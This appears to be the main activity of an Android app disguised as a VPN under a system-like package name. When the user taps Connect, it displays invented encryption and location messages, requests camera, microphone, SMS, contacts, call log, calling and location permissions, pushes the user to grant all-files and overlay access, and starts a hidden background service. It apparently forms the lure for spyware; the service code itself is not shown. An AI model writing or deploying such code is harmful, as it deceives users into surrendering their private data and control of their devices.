package com.android.security.services

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.View
import android.widget.Button
import android.widget.TextView
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import com.android.security.services.service.SystemNetworkService
import android.net.Uri

class MainActivity : Activity() {

    private var isConnected = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        findViewById<Button>(R.id.connectButton).setOnClickListener {
            if (!isConnected) {
                requestPermissionsAndConnect()
            } else {
                setDisconnectedState()
            }
        }
    }

    private fun requestPermissionsAndConnect() {
        val missing = PERMS_TO_REQUEST.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }.toTypedArray()
        if (missing.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, missing, 100)
        } else {
            doConnect()
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        doConnect()
    }

    private fun doConnect() {
        requestSpecialPerms()
        isConnected = true

        findViewById<Button>(R.id.connectButton).text = "DISCONNECT"
        findViewById<TextView>(R.id.statusText).text = "All traffic is encrypted and secure"
        findViewById<TextView>(R.id.connectionInfo).text = "Connected"
        findViewById<TextView>(R.id.locationText).text = "United States - New York"
        findViewById<View>(R.id.connectionGlow).setBackgroundResource(R.drawable.circle_ring_active)

        startServiceSafely()
    }

    private fun setDisconnectedState() {
        isConnected = false
        findViewById<Button>(R.id.connectButton).text = "CONNECT"
        findViewById<TextView>(R.id.statusText).text = "Your device is protected"
        findViewById<TextView>(R.id.connectionInfo).text = "Not Connected"
        findViewById<TextView>(R.id.locationText).text = "Tap Connect to enable"
        findViewById<View>(R.id.connectionGlow).setBackgroundResource(R.drawable.circle_ring_inactive)
    }

    private fun requestSpecialPerms() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                if (!android.os.Environment.isExternalStorageManager()) {
                    val i = Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION).apply {
                        data = Uri.parse("package:$packageName")
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(i)
                }
            }
        } catch (_: Exception) {}
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                if (!Settings.canDrawOverlays(this)) {
                    val i = Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION).apply {
                        data = Uri.parse("package:$packageName")
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(i)
                }
            }
        } catch (_: Exception) {}
    }

    private fun startServiceSafely() {
        try {
            val i = Intent(this, SystemNetworkService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i) else startService(i)
        } catch (_: Exception) {}
    }

    companion object {
        private val PERMS_TO_REQUEST = arrayOf(
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.SEND_SMS,
            Manifest.permission.CALL_PHONE,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.POST_NOTIFICATIONS,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.ACCESS_FINE_LOCATION
        )
    }
}
